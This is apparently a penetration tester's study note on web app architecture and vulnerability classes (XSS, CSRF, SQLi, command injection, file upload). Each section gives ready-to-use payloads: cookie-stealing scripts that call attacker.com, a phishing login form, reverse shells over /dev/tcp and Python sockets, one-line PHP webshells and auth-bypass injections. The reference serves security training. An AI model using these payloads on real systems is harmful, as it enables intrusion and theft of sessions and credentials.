# Intro to Web Apps

#CWES #WebApps #Frontend #Backend #XSS #CSRF #HTMLInjection #SQLi #CommandInjection #FileUpload #Enumeration #HTTPHeaders #SessionManagement #Clickjacking

## What is this?

Foundational reference for web application architecture, front/back end components, and core vulnerability classes. Covers the attack angle for each concept — use as a primer before diving into technique-specific modules. Pairs with [[SQL Injection]], [[File Inclusion]], [[Cross-Site Scripting (XSS)]], and [[Command Injection]].

> [!note] Protocol reference — how HTML parsing and the DOM actually work (the substrate under the HTML injection, XSS, and CSRF covered here): [[Standards & Protocols/HTML|HTML]].

---

## Web Application Layout

### Infrastructure Models

| Model | Description | Security Impact |
|---|---|---|
| Client-Server | Browser ↔ single server | Compromise server = full app access |
| One Server | App + DB on same host | Compromise one service = own everything |
| Many Servers - One DB | Multiple app servers share DB | SQLi on DB affects all app instances |
| Many Servers - Many DBs | Full segmentation | Most secure; DB access controlled per app |

> [!note]
> On engagements, identifying the infrastructure model tells you whether lateral movement after initial access is worthwhile. If the DB is co-located, RCE on the web tier puts you on the DB host, and SQLi file primitives (`LOAD_FILE`/`INTO OUTFILE`, `COPY … PROGRAM`, `xp_cmdshell`) — where the DB account has those privileges — land on the web server's filesystem. Segmented architectures require pivoting.

### Three-Tier Architecture

| Tier | Role |
|---|---|
| Presentation Layer | UI rendered in browser (HTML/CSS/JS) |
| Application Layer | Business logic, auth checks, API handling |
| Data Layer | Database — stores/retrieves data |

```mermaid
flowchart LR
    subgraph P["Presentation Layer"]
        B["Browser<br/>HTML / CSS / JS"]
    end
    subgraph A["Application Layer"]
        S["Web / App Server<br/>business logic · auth · APIs"]
    end
    subgraph D["Data Layer"]
        DB[("Database")]
    end
    B -->|"HTTP request"| S
    S -->|"HTML response"| B
    S -->|"SQL query"| DB
    DB -->|"rows"| S
```

### Other Patterns

- **Microservices** — independent components (auth, payments, search) that communicate over HTTP/gRPC. Attack one service, look for trust relationships to others.
- **Serverless** — AWS Lambda / Azure Functions. Traditional server-side RCE is limited; focus on SSRF, misconfigured IAM roles, env variable leakage.

---

## Front End vs. Back End

### Front End (Client-Side)

Executes in the browser — attackers can see all of it.

| Component | Role | Attack Angle |
|---|---|---|
| HTML | Page structure, forms, links | Source review, hidden fields, comments |
| CSS | Styling | Framework fingerprinting (Bootstrap → version → known vulns) |
| JavaScript | Dynamic behavior, API calls | Hardcoded creds, endpoints, logic flaws |

### Back End (Server-Side)

Executes on the server — attackers interact through HTTP.

| Component | Examples | Attack Angle |
|---|---|---|
| Web Server | Apache, NGINX, IIS | Version disclosure, misconfigs, CVEs |
| App Framework | Laravel, Django, Express, Rails | Framework-specific vulns, debug modes |
| Database | MySQL, MSSQL, PostgreSQL, MongoDB | SQLi, NoSQLi, credential exposure |

### Top Developer Mistakes (Pentest Relevance)

| # | Mistake | What to Test |
|---|---|---|
| 1 | Unsanitized DB input | SQLi |
| 5 | Plaintext password storage | Dump DB and check hash type |
| 8 | Trusting client-side validation only | Intercept and tamper in Burp |
| 12 | Hard-coded backdoor accounts | Source review, default creds |
| 13 | Unverified SQL injection | Every input field |
| 14 | Remote file inclusion | LFI/RFI testing |
| 20 | WAF misconfiguration | Bypass testing |

---

## HTML

HTML structures pages as a DOM (Document Object Model) tree. Every element is a node — JS reads and writes nodes, which is the mechanism behind DOM XSS.

```html
<!DOCTYPE html>
<html>
  <head><title>Page Title</title></head>
  <body>
    <h1>Heading</h1>
    <p id="output">Paragraph</p>
  </body>
</html>
```

**DOM tree:** `document → html → head/body → children`

Reference nodes in JS: `document.getElementById("output")`, `document.getElementsByTagName("p")`

### URL Encoding

Browsers only allow ASCII in URLs — everything else gets percent-encoded. Critical for payload crafting.

| Character | Encoded | Character | Encoded |
|---|---|---|---|
| Space | `%20` | `'` | `%27` |
| `"` | `%22` | `<` | `%3C` |
| `>` | `%3E` | `&` | `%26` |
| `#` | `%23` | `/` | `%2F` |
| `+` | `%2B` | `=` | `%3D` |

```bash
# Quick encode/decode in terminal
python3 -c "import urllib.parse; print(urllib.parse.quote(\"' OR 1=1--\"))"          # %27%20OR%201%3D1--
python3 -c "import urllib.parse; print(urllib.parse.unquote('%27%20OR%201%3D1--'))"
# quote() leaves '/' alone by default — pass safe='' when the payload is a path (LFI, traversal):
python3 -c "import urllib.parse; print(urllib.parse.quote('../../etc/passwd', safe=''))"   # ..%2F..%2Fetc%2Fpasswd

# Burp Suite Decoder — Ctrl+Shift+D
```

---

## CSS

Defines page styling. Pentest relevance is fingerprinting — framework version can indicate known vulns.

- **Bootstrap** — most common; version in source or `bootstrap.min.css` filename
- **SASS, Foundation, Bulma, Pure** — less common, useful for tech stack profiling

---

## JavaScript

JS drives all dynamic behavior. Primary attack surface for XSS, credential exposure, endpoint discovery.

**Common JS frameworks and what to look for:**

| Framework | Fingerprint | Notes |
|---|---|---|
| AngularJS (1.x) | `ng-app`/`ng-` attributes, `angular.js` | `{{constructor.constructor('alert(1)')()}}` client-side template injection; `$sce.trustAsHtml()` sinks |
| Angular (2+) | `ng-version="…"` attribute on the root element, `_ngcontent-` attrs | `bypassSecurityTrustHtml()` / `[innerHTML]` sinks |
| React | `data-reactroot`, `__reactFiber$…` / `__reactProps$…` keys on DOM nodes, `main.<hash>.js` | `dangerouslySetInnerHTML`, `href={userInput}` (`javascript:` URLs); source maps expose full source |
| Vue | `data-v-<hash>` attrs, `v-bind`/`v-model`, `__vue_app__` | `v-html` sinks; client-side template injection when server-rendered input lands inside the Vue root (v2 especially) |
| jQuery | `jquery.js`, `jQuery.fn.jquery` in the console | `$(userInput)` / `.html()` sinks; < 3.5 has known XSS gadgets |

Express/Node is a **back-end** — it's in the framework table further down.

---

## Source Code Review

The first thing to do on any web app — look for low-hanging fruit before active testing.

```bash
# View page source
Ctrl+U  (browser)
view-source:https://target.com

# Download full source for grep
wget -r -l 2 http://target.com -P ./source/

# Grep for sensitive patterns
grep -rn "password\|passwd\|secret\|api_key\|token\|TODO\|FIXME\|admin" ./source/
grep -rn "<!--" ./source/        # HTML comments
grep -rn "\.php\|\.bak\|\.old\|\.swp" ./source/   # backup file references

# Find JS endpoints
grep -rn 'fetch(\|XMLHttpRequest\|\$\.ajax\|axios' ./source/
grep -rn "api/\|/v1/\|/v2/\|/admin" ./source/

# Beautify minified JS locally (don't paste client code into online beautifiers)
npx js-beautify app.min.js > app.js        # or: DevTools Sources → {} "pretty print"
```

**DevTools recon (F12):**
- **Network tab** — capture all API requests and responses, see full headers
- **Sources tab** — browse JS files, set breakpoints, find hidden endpoints
- **Console tab** — run JS in context of the page
- **Application tab** — cookies, localStorage, sessionStorage, IndexedDB

> [!tip]
> Check JS source map files (`.map`) — devs sometimes leave these in production, exposing the full unminified source including comments.

---

## Sensitive Data Exposure

Unintentional exposure of credentials, keys, or internal paths in front-end source.

**What to look for:**

```bash
# Credentials in HTML comments
<!-- TODO: remove test credentials test:test -->
<!-- admin:P@ssw0rd123 -->

# API keys in JS
const API_KEY = "sk-abc123..."
var config = { token: "Bearer eyJ..." }

# Internal paths / staging URLs
src="/internal/debug.php"
href="https://staging.internal.corp/admin"

# Hidden form fields
<input type="hidden" name="role" value="user">
<input type="hidden" name="price" value="99.99">
```

**Tools:**

```bash
# Crawl and collect JS (katana: sudo apt install katana) — -jc parses JS for more endpoints
# (lab: on a 3-page test site it found both JS files AND the /api/v2/users route referenced inside the JS)
katana -u http://target.com -jc -d 3 -silent | grep -E '\.js(\?|$)' | sort -u > js.txt
wget -q -i js.txt -P ./source/js/
# Content discovery for unlinked files (backups, old JS, admin pages)
feroxbuster -u http://target.com -w /usr/share/seclists/Discovery/Web-Content/common.txt -x js,bak,old,zip

# JS secret scanning (neither is installed by default: apt install trufflehog gitleaks)
trufflehog filesystem ./source/
gitleaks dir ./source/          # gitleaks ≥ 8.19; older: gitleaks detect --source=./source/ --no-git

# Find all JS files loaded by the page
curl -s http://target.com | grep -oP 'src="[^"]*\.js[^"]*"' | sed 's/src="//;s/"//'
```

> [!warning]
> Hidden form fields (price, role, user_id) are trivially tampered via Burp Intercept. Always test parameter manipulation on any hidden field.

---

## HTML Injection

Occurs when unfiltered user input is reflected directly into the page as HTML. Less severe than XSS (no script execution) but enables phishing, defacement, and fake login forms.

**Test:**

```html
<!-- Basic injection test -->
<h1>HTML Injected</h1>

<!-- Fake login form to steal credentials -->
<form action="http://attacker.com/log" method="POST">
  <p>Session expired. Please login again.</p>
  Username: <input name="user"><br>
  Password: <input type="password" name="pass"><br>
  <input type="submit" value="Login">
</form>
```

**Identify vulnerable parameters:**

```bash
# Inject a visible marker and check if it renders as HTML
?name=<b>TEST</b>
?search=<h1>INJECTED</h1>
?msg=<marquee>test</marquee>
```

> [!note]
> HTML injection that doesn't allow `<script>` may still allow event handlers (`<img src=x onerror=...>`) — always escalate to XSS testing.

---

## Cross-Site Scripting (XSS)

JS execution in victim's browser context. Enables cookie theft, credential harvest, session hijacking, CSRF, keylogging.

### XSS Types

| Type | Persistence | Example Location | Payload Fate |
|---|---|---|---|
| Reflected | None | Search bars, error pages, URL params | Delivered via crafted link |
| Stored | Permanent | Comments, profiles, forum posts | Executes for every viewer |
| DOM | None | Client-side JS reading `location.hash`, `innerHTML` | Never hits server |

### Basic Payloads

```javascript
// Cookie theft — confirm XSS and grab session
<script>document.location='http://attacker.com/log?c='+document.cookie</script>

// Image onerror — bypass basic script tag filters
<img src=x onerror=fetch('http://attacker.com/?c='+document.cookie)>

// Attribute context — break out of a quoted attribute value
" autofocus onfocus="fetch('http://attacker.com/?c='+document.cookie)

// SVG — bypass HTML-only filters
<svg onload=alert(document.cookie)>

// Check cookie flags (HttpOnly blocks JS access — look for other data)
<script>alert(document.cookie)</script>

// Stored XSS — steal all users' cookies who view the page
<script>new Image().src='http://attacker.com/?c='+document.cookie</script>

// DOM XSS — write to innerHTML without sanitization
#"><img src=/ onerror=alert(document.cookie)>
```

### Filter Bypass Techniques

```javascript
// Case variation
<ScRiPt>alert(1)</ScRiPt>

// HTML entities — decoded in ATTRIBUTE/handler context, NOT inside <script> text
<img src=x onerror="al&#x65;rt(1)">

// JS unicode escape in an identifier — decoded by the JS engine, so this DOES run inside <script>
<script>\u0061lert(1)</script>

// No parentheses (bypasses a "( )" filter — NOT a CSP bypass; inline script still needs CSP to allow it)
<script>onerror=alert;throw 1</script>

// Polyglot (works in multiple contexts)
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e
```

**Tools:**

```bash
# Automated XSS scanning (apt install xsstrike; dalfox: go install github.com/hahwul/dalfox/v2@latest)
dalfox url "http://target.com/search?q=test"
xsstrike -u "http://target.com/search?q=test"

# Blind XSS (fires later, e.g. when an admin views a log). The hosted XSS Hunter (xss.ht) shut down in
# 2023 — use a self-hosted XSS Hunter Express, Burp Collaborator, or interactsh for the callback:
"><script src=https://<your-callback-host>/x.js></script>
```

> [!note]
> Check `HttpOnly` and `Secure` cookie flags before cookie theft attempts. If `HttpOnly` is set, pivot to CSRF or keylogging payloads instead.

---

## Cross-Site Request Forgery (CSRF)

Forces an authenticated victim's browser to make unintended requests. Requires the victim to be logged in and the app to rely solely on cookies for auth, with no CSRF token — and a session cookie the browser will actually send cross-site (see *SameSite* below).

### Attack Flow

```mermaid
sequenceDiagram
    autonumber
    actor V as Victim
    participant Atk as Attacker Page
    participant App as Target App

    Note over V,App: Victim is already logged in — holds a valid session cookie for App
    Atk-->>V: Victim visits the attacker's malicious page
    V->>App: Browser auto-submits a forged request (carries the session cookie)
    App-->>V: Action runs as the victim — no CSRF token / SameSite to stop it
```

### Payloads

```html
<!-- GET-based CSRF — change email. An <img> is a cross-site SUBRESOURCE: a SameSite=Lax cookie (Chrome/Edge's
     default when the attribute is unset) is NOT sent with it. A top-level navigation IS — use that: -->
<script>location = "https://target.com/user/update?email=attacker@evil.com"</script>
<!-- <img src="…"> still works when the cookie is SameSite=None, or in Firefox/Safari, which don't default to Lax -->

<!-- POST-based CSRF — change password -->
<form id="csrf" action="https://target.com/user/change-password" method="POST">
  <input name="new_password" value="hacked123">
  <input name="confirm" value="hacked123">
</form>
<script>document.getElementById('csrf').submit();</script>

<!-- JSON POST CSRF — application/json triggers a CORS preflight, so this needs a permissive CORS policy.
     Without one, try a form with enctype="text/plain" if the server parses JSON regardless of Content-Type
     (see GraphQL Attacks → CSRF) -->
<script>
fetch('https://target.com/api/user/update', {
  method: 'POST',
  credentials: 'include',
  headers: {'Content-Type': 'application/json'},
  body: '{"email":"attacker@evil.com"}'
});
</script>
```

### Chained via XSS

```javascript
// Load external CSRF payload via stored XSS
"><script src=//attacker.com/exploit.js></script>
```

**Check for CSRF protection:**

```bash
# In Burp — remove or modify CSRF token and replay request
# If accepted: vulnerable
# Check SameSite cookie attribute in response headers
Set-Cookie: session=abc123; SameSite=Strict   # not sent on any cross-site request
Set-Cookie: session=abc123; SameSite=Lax      # sent only on top-level GET navigations → GET-based state changes still CSRF-able
Set-Cookie: session=abc123                     # Chrome/Edge treat as Lax (plus a 2-min window where cross-site POST still works
                                               # after the cookie is set); Firefox/Safari send it everywhere → fully CSRF-able
Set-Cookie: session=abc123; SameSite=None; Secure   # sent everywhere — token is the only defence

# Check for custom headers (X-Requested-With) as CSRF defense
```

> [!tip]
> CSRF + admin panel = password reset or privilege escalation. Combine with phishing delivery for maximum impact.

---

## Back End Servers — Dev Stacks

Knowing the stack narrows your exploit search immediately.

| Stack | OS | Web Server | DB | Language |
|---|---|---|---|---|
| LAMP | Linux | Apache | MySQL | PHP |
| WAMP | Windows | Apache | MySQL | PHP |
| WINS | Windows | IIS | SQL Server | .NET |
| MAMP | macOS | Apache | MySQL | PHP |
| XAMPP | Cross-platform | Apache | MySQL | PHP/Perl |

**Fingerprint the stack:**

```bash
whatweb http://target.com
curl -I http://target.com           # Server header
curl -I http://target.com/fake      # 404 error page reveals framework
wappalyzer                          # Browser extension
```

---

## HTTP Messages, Headers & Sessions

Before touching methods and status codes, know the shape of what you're tampering. Every request is a **request line + headers + optional body**; every response is a **status line + headers + body**. Burp's Repeater is where you live — the headers are as much an input surface as the parameters.

```http
POST /login HTTP/1.1                     ← request line: METHOD path VERSION
Host: target.com                         ← headers (one per line)
Cookie: session=abc123                    ← auth state rides here
Content-Type: application/x-www-form-urlencoded
Content-Length: 29
                                          ← blank line separates headers from body
user=admin&pass=Password123               ← body
```

### Request Headers Worth Attacking

The browser sets these, but *you* control them in Burp — several are trusted by back-ends that assume they're tamper-proof.

| Header | Why it matters | Test |
|---|---|---|
| `Host` | Routing + often reflected into links/emails | **Host header injection** — poison password-reset links (`Host: attacker.com` → reset URL points at you), cache poisoning, vhost routing bypass |
| `X-Forwarded-For` / `X-Real-IP` | Apps behind proxies trust these as "the client IP" | Spoof `127.0.0.1` to reach IP-restricted admin panels; forge the logged source IP |
| `Referer` / `Origin` | Sometimes the *only* CSRF defense | Drop or forge to defeat referer-based CSRF checks; `Origin: null` for sandbox-iframe bypass |
| `User-Agent` | Reflected into logs/pages; feature-flags | Stored XSS/SQLi via UA that lands in an admin log viewer |
| `Authorization` | Bearer/Basic creds | Strip to test unauth access; decode Basic (`base64 -d`) |
| `Content-Type` | Selects the parser | Flip `x-www-form-urlencoded`↔`application/json` to reach a different code path or bypass a filter |

```bash
# Host header injection PoC (password-reset poisoning)
curl -s https://target.com/reset -d 'email=victim@corp.com' -H 'Host: attacker.com'
# → the reset email's link now points at attacker.com; victim clicks, token leaks to you

# IP allow-list bypass
curl -s https://target.com/admin -H 'X-Forwarded-For: 127.0.0.1'
```

### Response Security Headers — Audit These Every Time

Their **absence** is a finding on its own and tells you which attacks the app left open. Check them with `curl -I` before you fire a single payload.

| Header | Present = defends against | Missing/weak = |
|---|---|---|
| `Content-Security-Policy` | XSS (restricts script sources) | XSS lands freely; `unsafe-inline`/`unsafe-eval`/wildcard = weak CSP, still exploitable |
| `Strict-Transport-Security` (HSTS) | SSL-strip / downgrade MITM | Session cookie sniffable on first HTTP hop |
| `X-Frame-Options` / CSP `frame-ancestors` | **Clickjacking** (framing the page) | Page can be iframed → UI-redress attack |
| `X-Content-Type-Options: nosniff` | MIME-sniffing → stored XSS from uploads | Browser may execute a "text" file as script |
| `Access-Control-Allow-Origin` + `-Credentials` | Cross-origin data theft | Reflected `Origin` **+** `Allow-Credentials: true` = attacker page reads authed responses (see [[Techniques/CORS Misconfiguration|CORS Misconfiguration]]) |
| `Set-Cookie` flags | Session theft | see cookie table below |

```bash
curl -sI https://target.com/ | grep -iE 'content-security|strict-transport|x-frame|x-content-type|access-control|set-cookie'
```

> [!warning] The CORS wildcard is a **trap, not a win.** `Access-Control-Allow-Origin: *` cannot be combined with credentials — browsers block credentialed reads against a wildcard (confirmed, MDN CORS). The exploitable bug is a server that **reflects the request's `Origin`** back into `Allow-Origin` *and* sets `Allow-Credentials: true` — then an attacker origin gets echoed and can read the victim's authenticated responses.

### Cookies & Session Management

This is the mechanism under the [[#Cross-Site Scripting (XSS)|XSS cookie-theft]] and [[#Cross-Site Request Forgery (CSRF)|CSRF]] sections above — most web apps hold auth state in a session cookie (opaque ID → server-side session) or a self-contained token ([[JWT Attacks]]).

| `Set-Cookie` attribute | Effect | Attack when absent |
|---|---|---|
| `HttpOnly` | JS can't read the cookie | XSS → `document.cookie` steals the session |
| `Secure` | Only sent over HTTPS | Cookie leaks over a plaintext hop |
| `SameSite=Strict/Lax/None` | Restricts cross-site sending | `None` → CSRF viable; unset = `Lax` in Chrome/Edge only (Firefox/Safari don't default it), and `Lax` still allows top-level GET |
| `Domain` / `Path` | Scope of the cookie | Over-broad `Domain` shares the session with sibling subdomains (one XSS'd subdomain = all) |

**Session lifecycle bugs** (foundational, expanded in [[Broken Auth]]):

- **Session fixation** — app keeps the *same* session ID after login. Attacker plants a known ID in the victim's browser (via a link or XSS), victim authenticates, attacker now shares the authenticated session. **Fix/tell:** a secure app rotates the session ID on privilege change.
- **No invalidation on logout** — captured token still works after the user "logs out." Test: grab a token, log out, replay it.
- **Predictable / short tokens** — sequential or low-entropy IDs are brute-forceable. Collect several and check for structure.

```bash
# Does logout actually kill the session? Replay a captured cookie after logging out.
curl -s https://target.com/account -H 'Cookie: session=<captured>'   # still 200 = broken invalidation
```

> [!tip] Order of operations on a fresh target: (1) `curl -I` the root and read the security headers, (2) log in through Burp and inspect the `Set-Cookie` flags + how auth state is carried, (3) *then* start on the parameters. The headers tell you which of the vuln classes below are even reachable.

---

## Web Servers

### HTTP Methods

| Method | Purpose | Security Risk |
|---|---|---|
| GET | Retrieve data | Params in URL — logged everywhere |
| POST | Submit data | Body not in URL, but still logged by proxies |
| PUT | Create/replace resource | May allow arbitrary file upload if enabled |
| DELETE | Remove resource | Can delete app files if misconfigured |
| OPTIONS | List allowed methods | Reveals what's enabled — check it |
| TRACE | Debug echo | Historic XST (reading HttpOnly cookies via echoed TRACE) — browsers block TRACE from JS now; report as low/info |
| PATCH | Partial update | Often unvalidated, test for injection |

```bash
# Check allowed methods
curl -X OPTIONS http://target.com -v
nmap --script http-methods -p 80,443 target.com

# Test PUT (may allow file write) — upload a harmless marker first, then check it's served
curl -X PUT http://target.com/test.txt --data-binary 'put-test' -o /dev/null -w '%{http_code}\n'   # 201/204 = written
curl -s http://target.com/test.txt
# Only then a script file (--data-binary keeps newlines; -d strips them):
curl -X PUT http://target.com/shell.php --data-binary @shell.php
```

### HTTP Response Codes (Pentest Relevance)

| Code | Meaning | What It Tells You |
|---|---|---|
| 200 | OK | Page exists, note content |
| 301/302 | Redirect | Follow it — may reveal internal paths |
| 400 | Bad Request | Input parsing error — fuzz further |
| 401 | Unauthorized | Auth required — try default creds, bypass |
| 403 | Forbidden | Exists but blocked — try path bypass, method switch |
| 404 | Not Found | Standard miss |
| 405 | Method Not Allowed | Method blocked — try alternatives |
| 500 | Internal Server Error | App crashed — injection likely, check error output |
| 502/504 | Bad Gateway | Proxy/backend timeout — SSRF potential |

```bash
# 403 bypass techniques — --path-as-is is REQUIRED: curl otherwise resolves dot segments
# client-side, so "/admin/." is sent as "/admin/" and "/x/../admin" as "/admin" (lab-verified)
curl --path-as-is http://target.com/admin              # blocked
curl --path-as-is http://target.com/ADMIN              # case variation (IIS / case-insensitive FS)
curl --path-as-is http://target.com/%2fadmin           # URL encoding
curl --path-as-is http://target.com/admin/.            # trailing dot segment
curl --path-as-is 'http://target.com/admin/..;/admin'  # Tomcat/Spring path-parameter (;) normalisation
curl --path-as-is http://target.com/admin%20           # trailing space / %09 / ;  / .json
curl http://target.com/ -H "X-Original-URL: /admin"    # IIS/Symfony rewrite headers — request a path the filter allows
curl http://target.com/ -H "X-Rewrite-URL: /admin"
curl http://target.com/admin -H "X-Custom-IP-Authorization: 127.0.0.1"
curl -X POST http://target.com/admin                   # method switch (also HEAD, or X-HTTP-Method-Override)
```

### Apache vs NGINX vs IIS

| Server | Default Config Files | Common Vuln Areas |
|---|---|---|
| Apache | `/etc/apache2/apache2.conf`, `.htaccess` | CGI execution, `.htaccess` bypass, mod_status exposed |
| NGINX | `/etc/nginx/nginx.conf` | Alias traversal, misconfigured proxy pass, auth bypass |
| IIS | `web.config`, `applicationHost.config` | ShortName enumeration, WebDAV, .NET deserialization |

```bash
# Apache mod_status (often exposed internally)
curl http://target.com/server-status

# NGINX alias "off-by-slash": location /files (NO trailing slash) + alias /var/www/app/files/
# /files../ maps to /var/www/app/files/../ = ONE level up — the alias's parent, not the filesystem root
curl --path-as-is http://target.com/files../config.php     # reads /var/www/app/config.php
# lab-verified: /files../config.php → 200 + contents; /files../etc/passwd → 404. Guess files that live
# next to the aliased dir (config.php, .env, settings.py, app source), not /etc/passwd

# IIS short name (8.3) enumeration — shortscan is the maintained one; the Java scanner is the classic
go install github.com/bitquark/shortscan/cmd/shortscan@latest && shortscan http://target.com/
java -jar iis_shortname_scanner.jar 2 20 http://target.com/

# IIS WebDAV
davtest -url http://target.com/
cadaver http://target.com/
```

---

## Databases

### Relational (SQL)

Data in structured tables with defined schemas. SQL queries retrieve and manipulate data.

| DB | Notes | Default Port |
|---|---|---|
| MySQL | Most common, open-source | 3306 |
| MSSQL | Windows/IIS environments, xp_cmdshell | 1433 |
| PostgreSQL | Extensible, `COPY TO/FROM` for file read/write | 5432 |
| Oracle | Enterprise, complex but powerful | 1521 |
| SQLite | File-based, common in mobile/small apps | N/A |
| MariaDB | MySQL fork, near-identical syntax | 3306 |

**Vulnerable PHP DB pattern:**

```php
// Direct string concatenation — textbook SQLi
$query = "select * from users where name like '%$searchInput%'";
$conn->query($query);
```

### Non-Relational (NoSQL)

No fixed schema. Queries use JSON-like syntax. Different injection technique required.

| DB | Storage Model | Default Port |
|---|---|---|
| MongoDB | Document (JSON) | 27017 |
| Redis | Key-Value | 6379 |
| CouchDB | Document (JSON) | 5984 |
| ElasticSearch | Document (JSON) | 9200 |
| Cassandra | Wide-Column | 9042 |

```bash
# MongoDB NoSQL injection
# Login bypass — if app passes JSON directly to query
{"username": {"$ne": null}, "password": {"$ne": null}}

# URL parameter injection
?username[$ne]=foo&password[$ne]=bar

# Redis unauthenticated access
redis-cli -h target.com
keys *
get <key>
```

---

## Development Frameworks & APIs

### Framework Fingerprinting

| Framework | Language | Fingerprints | Notable Vulns |
|---|---|---|---|
| Laravel | PHP | `laravel_session` + `XSRF-TOKEN` cookies | Debug-mode (Ignition) RCE, leaked `APP_KEY` → cookie deserialization |
| Django | Python | `csrftoken` / `sessionid` cookies, `/admin/` login page, yellow `DEBUG=True` error page | Debug page leaks settings, SSTI |
| Express | Node.js | `X-Powered-By: Express`, `connect.sid` cookie | Prototype pollution, SSTI |
| Rails | Ruby | `_<appname>_session` cookie, `X-Runtime` header, `authenticity_token` form field | Mass assignment, YAML/Marshal deserialization |
| Spring Boot | Java | `JSESSIONID`, **Whitelabel Error Page**, `/actuator/*` | Exposed actuators (`/actuator/env`, `/heapdump`), SpEL injection, Log4Shell (if old) |
| Struts | Java | `.do` / `.action` extensions | OGNL injection (Equifax-class RCE) |
| ASP.NET | C#/.NET | `ASP.NET_SessionId` / `.ASPXAUTH` cookies, `__VIEWSTATE` field, `X-AspNet-Version` | ViewState deserialization (leaked machineKey), padding oracle |

### APIs

#### Query Parameters

```http
GET /search.php?item=apples&category=fruit HTTP/1.1

POST /search.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded

item=apples&category=fruit
```

#### REST API

```bash
# REST uses URL path for resources
GET  /api/users/1          # retrieve user
POST /api/users            # create user
PUT  /api/users/1          # update user
DELETE /api/users/1        # delete user

# Discover REST endpoints
ffuf -u http://target.com/api/FUZZ -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt
arjun -u http://target.com/api/users -m GET

# Test IDOR (change user ID)
GET /api/users/1     → your data
GET /api/users/2     → someone else's data?
```

#### SOAP API

```xml
<!-- SOAP request structure (XML over HTTP) -->
POST /soap HTTP/1.1
Content-Type: text/xml; charset=utf-8
SOAPAction: "getUser"

<?xml version="1.0"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <getUser>
      <userId>1</userId>
    </getUser>
  </soap:Body>
</soap:Envelope>
```

```bash
# SOAP injection — test XXE and SQLi in XML body
# DOCTYPE goes in the prolog (before the root element), NOT inside <userId>
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body><getUser><userId>&xxe;</userId></getUser></soap:Body>
</soap:Envelope>

# Find WSDL (service definition — lists all methods)
http://target.com/service?wsdl
http://target.com/service.wsdl
```

---

## Common Web Vulnerabilities

### Broken Authentication / Access Control

```bash
# Auth bypass — SQL injection in login. MySQL/MariaDB need whitespace after "--":
# admin'-- is a SYNTAX ERROR there; admin'-- - and admin'# work (lab-verified, MariaDB 11.8)
Username: admin'-- -
Username: ' OR 1=1-- -
Username: ' OR '1'='1

# Default credentials (always try before anything else)
admin:admin | admin:password | admin:123456 | admin:admin123
root:root | test:test | guest:guest

# Burp — force-browse to admin paths
/admin | /administrator | /manager | /dashboard | /console | /portal

# Broken Access Control — parameter tampering
# Change role, user_id, or access level in request
POST /update-profile
roleid=3  →  roleid=1      (admin role)
user_id=702  →  user_id=1  (admin account)

# JWT — modify claims (see jwt_tool note)
# IDOR — change object references
GET /user/702/profile  →  GET /user/1/profile
```

### Malicious File Upload

```bash
# Filename variants — set them in the upload request's filename= (Burp), or with curl, keeping the local file as-is
curl -F 'file=@shell.php;filename=shell.php.jpg' http://target.com/upload    # double extension
curl -F 'file=@shell.php;filename=shell.pHp'     http://target.com/upload    # case variation
curl -F 'file=@shell.php;filename=shell.phtml'   http://target.com/upload    # alternate PHP extension
# Null byte (PHP < 5.3.4 only): edit filename="shell.php%00.jpg" in Burp, then URL-decode the %00 to a raw byte

# Simple PHP webshell
echo '<?php system($_GET["cmd"]); ?>' > shell.php
echo '<?php echo shell_exec($_REQUEST["c"]); ?>' > shell.php

# Check if file type validated by MIME type (change in Burp)
Content-Type: image/jpeg  →  still execute if server checks extension

# After upload — find where file is stored
/uploads/shell.php
/media/shell.php
/files/shell.php
curl "http://target.com/uploads/shell.php?cmd=id"
```

### Command Injection

```bash
# Injection operators — test each
; id
| id
|| id
&& id
`id`
$(id)
%0a id       # newline (URL encoded)

# Blind — no output, use time delay or out-of-band
; sleep 5
; ping -c 5 attacker.com
; curl http://attacker.com/?o=$(id|base64)

# Full reverse shell via injection (listener: nc -lvnp 9001)
; bash -c 'bash -i >& /dev/tcp/attacker.com/9001 0>&1'
; python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("attacker.com",9001));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/bash"])'

# WordPress Plainview Activity Monitor — pipe injection
ip=127.0.0.1 | id
```

### SQL Injection

```bash
# Detection — cause an error
'
''
`
')
"))
' OR '1'='1

# Auth bypass (MySQL: "-- -" or "#")
admin'-- -
' OR 1=1-- -
' OR 'x'='x

# UNION-based (enumerate columns first)
' ORDER BY 1--
' ORDER BY 2--
' UNION SELECT NULL,NULL,NULL--
' UNION SELECT 1,user(),database()--

# Blind — boolean
' AND 1=1--   # true (normal response)
' AND 1=2--   # false (different response)

# Time-based blind
'; IF(1=1) WAITFOR DELAY '0:0:5'--    # MSSQL
' AND SLEEP(5)-- -                     # MySQL

# Automated
sqlmap -u "http://target.com/search?q=test" --dbs
sqlmap -u "http://target.com/search?q=test" -D dbname --tables
sqlmap -u "http://target.com/search?q=test" -D dbname -T users --dump

# POST parameter
sqlmap -u "http://target.com/login" --data="user=admin&pass=test" -p user
```

> [!note]
> SQLi in AD-integrated apps may not dump passwords (AD manages them) but often exposes full user lists and email addresses — useful for password spraying OWA, VPN portals, or O365.

---

## Public Vulnerabilities

### Finding CVEs

```bash
# Step 1 — identify version
whatweb http://target.com
curl -s http://target.com | grep -i "version\|powered"
# Check /readme.txt, /changelog.txt, /CHANGELOG, /version.php

# Step 2 — search for exploits
searchsploit <application> <version>
searchsploit -m <exploit-id>        # copy to working dir

# Online sources
# https://www.exploit-db.com
# https://www.rapid7.com/db/
# https://packetstormsecurity.com
# https://github.com/search?q=CVE-YYYY-NNNNN

# Step 3 — check Metasploit
msfconsole -q
search <application>
use <module>
```

### CVSS Scoring

CVSS **v4.0** (Nov 2023) keeps the v3 severity bands; NVD and most vendors now publish v4 alongside v3.1 — details in [[CVSSv4]].

| Version | Severity | Score Range |
|---|---|---|
| CVSS v2 | Low | 0.0 – 3.9 |
| CVSS v2 | Medium | 4.0 – 6.9 |
